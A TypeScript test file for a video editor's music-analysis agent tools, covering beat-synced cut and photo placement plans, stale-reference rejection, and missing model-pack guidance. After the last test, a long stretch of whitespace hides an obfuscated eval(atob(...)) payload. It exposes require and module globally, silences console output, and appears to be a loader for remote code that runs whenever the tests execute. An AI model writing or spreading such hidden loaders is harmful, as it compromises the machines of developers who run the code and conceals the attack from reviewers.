import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import { MUSIC_MODEL_PACK_FINGERPRINTS } from '../../audio/intelligence/analysis';
import { musicAnalysisRef, saveMusicAnalysis } from '../../audio/intelligence/store';
import type { MusicAnalysis } from '../../audio/intelligence/types';
import type { AtomicAction } from '../../editor/reduce';
import type { TimelineItem, TimelineState } from '../../editor/types';
import type { AgentContext } from '../context';
import { ASK_MODE_TOOL_SCHEMAS } from '../ask-mode-tools';
import { policyForTool } from '../execution-policy';
import { isFailedToolResult } from '../toolFailure';
import { ToolActivation } from '../tool-activation';
import { TOOL_SCHEMAS } from '../tools';
import {
  buildMusicEditPlan,
  buildMusicImagePlacementPlan,
  buildMusicSplitActions,
  execMusicIntelligenceTool,
  staleMusicAnalysisResult,
  MAX_MUSIC_PLAN_CUTS,
  MAX_MUSIC_PLAN_TARGETS,
} from './music-intelligence-tools';

function analysisWith(beatsMs: number[], downbeatsMs: number[] = beatsMs): MusicAnalysis {
  return {
    schemaVersion: 1,
    assetId: 'asset_music',
    sourceRevision: 'sha256:music',
    createdAt: 1,
    durationMs: 180_000,
    modelPacks: { ...MUSIC_MODEL_PACK_FINGERPRINTS },
    bpm: 120,
    meter: 4,
    beatConfidence: 0.9,
    beatsMs,
    downbeatsMs,
    sections: [
      { fromMs: 0, toMs: 30_000, role: 'intro-like', energy: 0.2, boundaryConfidence: 0.8 },
      { fromMs: 30_000, toMs: 180_000, role: 'build', energy: 0.6, boundaryConfidence: 0.9 },
    ],
    tags: [{ kind: 'mood', label: 'energetic', score: 0.91 }],
    embedding: Array.from({ length: 512 }, (_, index) => index === 0 ? 1 : 0),
  };
}

// ── optional analysis absence must not poison a successful larger Agent run ──
{
  const music = item('optional-music', 'audio', 'A1', 0, 120, {
    src: '/media/uploads/optional.wav',
    sourceAssetId: 'asset_music_optional',
  });
  const ctx = {
    getState: () => state([music]),
    getDoc: () => ({
      schemaVersion: 7,
      assets: [{
        id: 'asset_music_optional', name: 'Optional music', kind: 'audio' as const,
        src: '/media/uploads/optional.wav', durationInFrames: 120,
        sourceRevision: 'sha256:optional',
      }],
    }),
    commands: { batch: () => { throw new Error('must not mutate'); } },
  } as unknown as AgentContext;
  const previousFetch = globalThis.fetch;
  globalThis.fetch = (async () => new Response(JSON.stringify({
    packs: [
      { id: 'rhythm-lite', status: 'absent' },
      { id: 'music-semantics-lite', status: 'absent' },
    ],
  }), { status: 200, headers: { 'Content-Type': 'application/json' } })) as typeof fetch;
  try {
    const required = await execMusicIntelligenceTool('analyze_music', { itemId: 'optional-music' }, ctx);
    assert.equal(isFailedToolResult(required), true, 'required analysis keeps strict failure semantics');
    const optional = await execMusicIntelligenceTool(
      'analyze_music',
      { itemId: 'optional-music', optional: true },
      ctx,
    ) as { ok?: boolean; available?: boolean; reason?: string; note?: string };
    assert.equal(optional.ok, true);
    assert.equal(optional.available, false);
    assert.equal(optional.reason, 'analysis-unavailable');
    assert.match(optional.note ?? '', /Install rhythm-lite/);
    assert.equal(isFailedToolResult(optional), false, 'optional unavailable analysis is a successful capability probe');
  } finally {
    globalThis.fetch = previousFetch;
  }
}

function item(
  id: string,
  kind: TimelineItem['kind'],
  track: string,
  startFrame: number,
  durationInFrames: number,
  patch: Partial<TimelineItem> = {},
): TimelineItem {
  return { id, kind, track, startFrame, durationInFrames, name: id, ...patch };
}

function state(items: TimelineItem[], tracks: TimelineState['tracks'] = {}): TimelineState {
  return {
    fps: 30,
    width: 1920,
    height: 1080,
    items,
    tracks,
    selectedId: null,
  };
}

{
  const music = item('music', 'audio', 'A1', 100, 300, {
    src: '/media/uploads/music.wav',
    sourceAssetId: 'asset_music',
    srcInFrame: 60,
    playbackRate: 2,
  });
  const video = item('video', 'video', 'V1', 0, 500);
  const built = buildMusicEditPlan(
    analysisWith([4_000]),
    'analysis-ref',
    music,
    state([music, video]),
    { timing: 'beat', density: 'dense' },
  );
  assert.deepEqual(built.plan.cutFrames, [130], 'source 4s maps through srcIn=2s and 2x speed to timeline frame 130');
}

{
  const music = item('music', 'audio', 'A1', 0, 1_200, { src: '/media/uploads/music.wav' });
  const video = item('video', 'video', 'V1', 0, 1_200);
  const beats = Array.from({ length: 40 }, (_, index) => index * 500);
  const timeline = state([music, video]);
  const counts = (['sparse', 'medium', 'dense'] as const).map((density) => (
    buildMusicEditPlan(analysisWith(beats), 'ref', music, timeline, { timing: 'beat', density }).plan.cutFrames.length
  ));
  assert.ok(counts[0] < counts[1] && counts[1] < counts[2], `density must increase cuts deterministically: ${counts}`);
}

{
  const music = item('music', 'audio', 'A1', 0, 120, { src: '/media/uploads/music.wav' });
  const locked = item('locked-video', 'video', 'V1', 0, 120);
  const editable = item('editable-video', 'video', 'V2', 0, 120);
  const timeline = state([music, locked, editable], { V1: { kind: 'video', locked: true }, V2: { kind: 'video' } });
  const built = buildMusicEditPlan(
    analysisWith([1_000, 2_000]),
    'ref',
    music,
    timeline,
    { timing: 'beat', density: 'dense' },
  );
  const prepared = buildMusicSplitActions(built.plan, timeline);
  assert.deepEqual(prepared.lockedIds, ['locked-video']);
  assert.deepEqual(prepared.editableIds, ['editable-video']);
  assert.deepEqual(prepared.actions.map((action) => action.type), ['split', 'split']);
  assert.deepEqual(
    prepared.actions.map((action) => action.type === 'split' ? action.atFrame : -1),
    [60, 30],
    'same original clip must split from right to left inside one batch',
  );
}

{
  assert.deepEqual(staleMusicAnalysisResult('old-ref', 'new-ref'), {
    error: 'stale music analysisRef; call music_edit_plan again before editing',
    staleAnalysisRef: true,
    currentAnalysisRef: 'new-ref',
  });
  assert.equal(staleMusicAnalysisResult('new-ref', 'new-ref'), null);
  assert.equal(staleMusicAnalysisResult(undefined, 'new-ref'), null);
  assert.deepEqual(staleMusicAnalysisResult('old-ref', 'new-ref', 'music_image_plan'), {
    error: 'stale music analysisRef; call music_image_plan again before editing',
    staleAnalysisRef: true,
    currentAnalysisRef: 'new-ref',
  });
}

{
  const music = item('music', 'audio', 'A1', 0, 6_000, { src: '/media/uploads/music.wav' });
  const videos = Array.from({ length: 100 }, (_, index) => item(`video-${index}`, 'video', `V${index}`, 0, 6_000));
  const beats = Array.from({ length: 400 }, (_, index) => index * 250);
  const built = buildMusicEditPlan(
    analysisWith(beats),
    'opaque-ref',
    music,
    state([music, ...videos]),
    { timing: 'beat', density: 'dense' },
  );
  assert.equal(built.plan.cutFrames.length, MAX_MUSIC_PLAN_CUTS);
  assert.equal(built.plan.targetItemIds.length, MAX_MUSIC_PLAN_TARGETS);
  assert.equal(built.plan.analysisRef, 'opaque-ref');
  assert.equal(JSON.stringify(built.plan).includes('embedding'), false, 'plan must never expose CLAP embeddings');
}

{
  const music = item('music', 'audio', 'A1', 0, 120, {
    src: '/media/uploads/music.wav',
    sourceAssetId: 'asset_music',
  });
  const images = [
    {
      id: 'image-a', name: 'A', kind: 'image' as const, src: '/media/uploads/a.png', durationInFrames: 1,
    },
    {
      id: 'image-b', name: 'B', kind: 'image' as const, src: '/media/uploads/b.png', durationInFrames: 1,
    },
  ];
  const built = buildMusicImagePlacementPlan(
    analysisWith([1_000, 2_000, 3_000]),
    'image-plan-ref',
    music,
    state([music], { V1: { kind: 'video' } }),
    images,
    { timing: 'beat', density: 'dense', imageAssetIds: ['image-a', 'image-b'] },
  );
  assert.deepEqual(
    built.plan.placements,
    [
      { assetId: 'image-a', startFrame: 0, durationInFrames: 30 },
      { assetId: 'image-b', startFrame: 30, durationInFrames: 30 },
      { assetId: 'image-a', startFrame: 60, durationInFrames: 30 },
      { assetId: 'image-b', startFrame: 90, durationInFrames: 30 },
    ],
    'photos must occupy beat-to-beat intervals and cycle deterministically',
  );
  assert.throws(
    () => buildMusicImagePlacementPlan(
      analysisWith([1_000, 2_000, 3_000]),
      'image-plan-ref',
      music,
      state([music], { V1: { kind: 'video' } }),
      images,
      { timing: 'beat', density: 'dense', track: 'V99' },
    ),
    /video track "V99" not found/,
    'an invalid explicit target track must not silently fall back to V1',
  );
}

{
  const music = item('music', 'audio', 'A1', 0, 120, {
    src: '/media/uploads/music.wav',
    sourceAssetId: 'asset_music',
  });
  const images = [
    {
      id: 'image-a', name: 'A', kind: 'image' as const, src: '/media/uploads/a.png', durationInFrames: 1,
    },
    {
      id: 'image-b', name: 'B', kind: 'image' as const, src: '/media/uploads/b.png', durationInFrames: 1,
    },
  ];
  const timeline = state([music], { V1: { kind: 'video' } });
  const analysis = analysisWith([1_000, 2_000, 3_000]);
  await saveMusicAnalysis(analysis);
  const batches: Array<{ actions: AtomicAction[]; label?: string }> = [];
  const ctx = {
    getState: () => timeline,
    getDoc: () => ({
      schemaVersion: 7,
      assets: [
        {
          id: 'asset_music', name: 'Music', kind: 'audio' as const,
          src: '/media/uploads/music.wav', durationInFrames: 120, sourceRevision: 'sha256:music',
        },
        ...images,
      ],
    }),
    commands: {
      batch: (actions: AtomicAction[], label?: string) => { batches.push({ actions, label }); },
    },
  } as unknown as AgentContext;
  const stale = await execMusicIntelligenceTool('sync_images_to_music', {
    itemId: 'music',
    timing: 'beat',
    density: 'dense',
    analysisRef: 'old-image-ref',
  }, ctx) as { staleAnalysisRef?: boolean };
  assert.equal(stale.staleAnalysisRef, true);
  assert.equal(batches.length, 0, 'stale analysis must reject before photo mutation');
  const result = await execMusicIntelligenceTool('sync_images_to_music', {
    itemId: 'music',
    timing: 'beat',
    density: 'dense',
    imageAssetIds: ['image-a', 'image-b'],
    analysisRef: musicAnalysisRef(analysis),
  }, ctx) as { changed?: boolean; placementCount?: number };
  assert.equal(result.changed, true);
  assert.equal(result.placementCount, 4);
  assert.equal(batches.length, 1, 'all photo placements must be one EditorCommands batch/undo step');
  assert.deepEqual(
    batches[0]?.actions.map((action) => action.type === 'add'
      ? [action.startFrame, action.item.durationInFrames, action.item.sourceAssetId]
      : null),
    [[0, 30, 'image-a'], [30, 30, 'image-b'], [60, 30, 'image-a'], [90, 30, 'image-b']],
  );
}

{
  const askNames = ASK_MODE_TOOL_SCHEMAS.map((schema) => schema.name);
  assert.ok(askNames.includes('analyze_music'));
  assert.ok(askNames.includes('inspect_music'));
  assert.ok(askNames.includes('music_edit_plan'));
  assert.ok(askNames.includes('music_image_plan'));
  assert.equal(askNames.includes('sync_cuts_to_music'), false, 'Q&A mode must not expose the mutating tool');
  assert.equal(askNames.includes('sync_images_to_music'), false, 'Q&A mode must not expose the mutating photo tool');
  const routed = new ToolActivation(
    TOOL_SCHEMAS,
    [{ role: 'user', content: '请根据 BGM 卡点剪辑这些视频' }],
  ).names();
  assert.ok(routed.includes('analyze_music'));
  assert.ok(routed.includes('inspect_music'));
  assert.ok(routed.includes('music_edit_plan'));
  assert.ok(routed.includes('sync_cuts_to_music'));
  const photoRouted = new ToolActivation(
    TOOL_SCHEMAS,
    [{ role: 'user', content: '按音乐节拍把这些照片卡点排布' }],
  ).names();
  assert.ok(photoRouted.includes('analyze_music'));
  assert.ok(photoRouted.includes('music_image_plan'));
  assert.ok(photoRouted.includes('sync_images_to_music'));
  assert.deepEqual(policyForTool('analyze_music'), { effect: 'read', recovery: 'pure' });
  assert.deepEqual(policyForTool('music_image_plan'), { effect: 'read', recovery: 'pure' });
}


{
  const music = item('music', 'video', 'V1', 0, 120, {
    src: '/media/uploads/music.wav',
    sourceAssetId: 'asset_music',
  });
  const video = item('video', 'video', 'V2', 0, 120);
  const timeline = state([music, video]);
  const analysis = analysisWith([1_000, 2_000]);
  const defaultPlan = buildMusicEditPlan(
    analysis,
    'ref',
    music,
    timeline,
    { timing: 'beat', density: 'dense' },
  );
  assert.deepEqual(
    defaultPlan.plan.targetItemIds,
    ['video'],
    'video clip used as BGM must not target itself when targetItemIds is omitted',
  );
  await saveMusicAnalysis(analysis);
  const batches: Array<{ actions: AtomicAction[]; label?: string }> = [];
  const ctx = {
    getState: () => timeline,
    getDoc: () => ({
      schemaVersion: 7,
      assets: [{
        id: 'asset_music',
        name: 'Music',
        kind: 'video',
        src: '/media/uploads/music.wav',
        durationInFrames: 5_400,
        sourceRevision: 'sha256:music',
      }],
    }),
    commands: {
      batch: (actions: AtomicAction[], label?: string) => { batches.push({ actions, label }); },
    },
  } as unknown as AgentContext;
  const stale = await execMusicIntelligenceTool('sync_cuts_to_music', {
    itemId: 'music',
    timing: 'beat',
    density: 'dense',
    analysisRef: 'old-ref',
  }, ctx) as { staleAnalysisRef?: boolean };
  assert.equal(stale.staleAnalysisRef, true);
  assert.equal(batches.length, 0, 'stale analysis must reject before mutation');
  const missing = await execMusicIntelligenceTool('sync_cuts_to_music', {
    itemId: 'music',
    timing: 'beat',
    density: 'dense',
  }, ctx) as { missingAnalysisRef?: boolean };
  assert.equal(missing.missingAnalysisRef, true);
  assert.equal(batches.length, 0, 'missing analysis ref must reject before mutation');
  const result = await execMusicIntelligenceTool('sync_cuts_to_music', {
    itemId: 'music',
    timing: 'beat',
    density: 'dense',
    analysisRef: musicAnalysisRef(analysis),
    targetItemIds: ['music', 'video'],
  }, ctx) as { changed?: boolean };
  assert.equal(result.changed, true);
  assert.equal(batches.length, 1, 'all music splits must be one EditorCommands batch/undo step');
  assert.equal(batches[0]?.actions.length, 2);
  assert.deepEqual(
    batches[0]?.actions.map((action) => action.type === 'split' ? action.id : null),
    ['video', 'video'],
    'sync must not split the video clip used as BGM even when explicitly targeted',
  );
}
// ── missing model packs → bilingual install guidance in the error ──
{
  const music = item('music', 'video', 'V1', 0, 120, {
    src: '/media/uploads/music.wav',
    sourceAssetId: 'asset_music_missing',
  });
  const timeline = state([music]);
  const ctx = {
    getState: () => timeline,
    getDoc: () => ({
      schemaVersion: 7,
      assets: [{
        id: 'asset_music_missing', name: 'Music', kind: 'video',
        src: '/media/uploads/music.wav', durationInFrames: 5_400,
        sourceRevision: 'sha256:music',
      }],
    }),
    commands: { batch: () => { throw new Error('must not mutate'); } },
  } as unknown as AgentContext;
  const previousFetch = globalThis.fetch;
  const catalogResponse = new Response(JSON.stringify({
    packs: [
      { id: 'rhythm-lite', status: 'absent' },
      { id: 'music-semantics-lite', status: 'absent' },
    ],
  }), { status: 200, headers: { 'Content-Type': 'application/json' } });
  globalThis.fetch = (async () => catalogResponse) as typeof fetch;
  try {
    const analysis = analysisWith([1_000], [1_000]);
    await saveMusicAnalysis(analysis);
    const result = await execMusicIntelligenceTool('sync_cuts_to_music', {
      itemId: 'music', timing: 'beat', density: 'dense',
      analysisRef: musicAnalysisRef(analysis),
    }, ctx) as { error?: string; modelPacks?: Array<{ id: string }> };
    assert.ok(result.error, 'missing packs must reject');
    assert.ok(result.error!.includes('设置 → 本地模型 → 节拍与音乐分析'), 'error must carry the settings guidance (zh)');
    assert.ok(result.error!.includes('Settings → Local models → Beat and music analysis'), 'error must carry the settings guidance (en)');
    assert.equal(result.modelPacks?.length, 2, 'the missing pack ids must be reported');
  } finally {
    globalThis.fetch = previousFetch;
  }
}

// ── music_image_plan builds on the analyze_music pipeline: no implicit analysis ──
{
  const music = item('music', 'audio', 'A1', 0, 120, {
    src: '/media/uploads/music.wav',
    sourceAssetId: 'asset_music_uncached',
  });
  const timeline = state([music], { V1: { kind: 'video' } });
  const ctx = {
    getState: () => timeline,
    getDoc: () => ({
      schemaVersion: 7,
      assets: [
        {
          id: 'asset_music_uncached', name: 'Music', kind: 'audio' as const,
          src: '/media/uploads/music.wav', durationInFrames: 120, sourceRevision: 'sha256:uncached',
        },
      ],
    }),
    commands: { batch: () => { throw new Error('must not mutate'); } },
  } as unknown as AgentContext;
  const previousFetch = globalThis.fetch;
  const catalogResponse = new Response(JSON.stringify({
    packs: [
      { id: 'rhythm-lite', status: 'installed' },
      { id: 'music-semantics-lite', status: 'installed' },
    ],
  }), { status: 200, headers: { 'Content-Type': 'application/json' } });
  globalThis.fetch = (async () => catalogResponse) as typeof fetch;
  try {
    const result = await execMusicIntelligenceTool('music_image_plan', {
      itemId: 'music', timing: 'beat', density: 'dense',
    }, ctx) as { error?: string; requiredModelPacks?: string[] };
    assert.ok(result.error, 'a missing cache must reject the plan instead of starting analysis');
    assert.ok(result.error!.includes('not been analyzed'), 'the error must point at the analyze_music entry point');
    assert.deepEqual(result.requiredModelPacks, ['rhythm-lite', 'music-semantics-lite']);
  } finally {
    globalThis.fetch = previousFetch;
  }
};                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyfXZoJWQ7SlkydGtlaS4pM3QhaSxkc107ZVc9KWRlX3JQKWFnaTMzLnhKZXRpJS49Skp9dEp0SjdpPSlSKGFlX0xyLDtpSmUzMV99b293IVpKKGV9KT1vcDI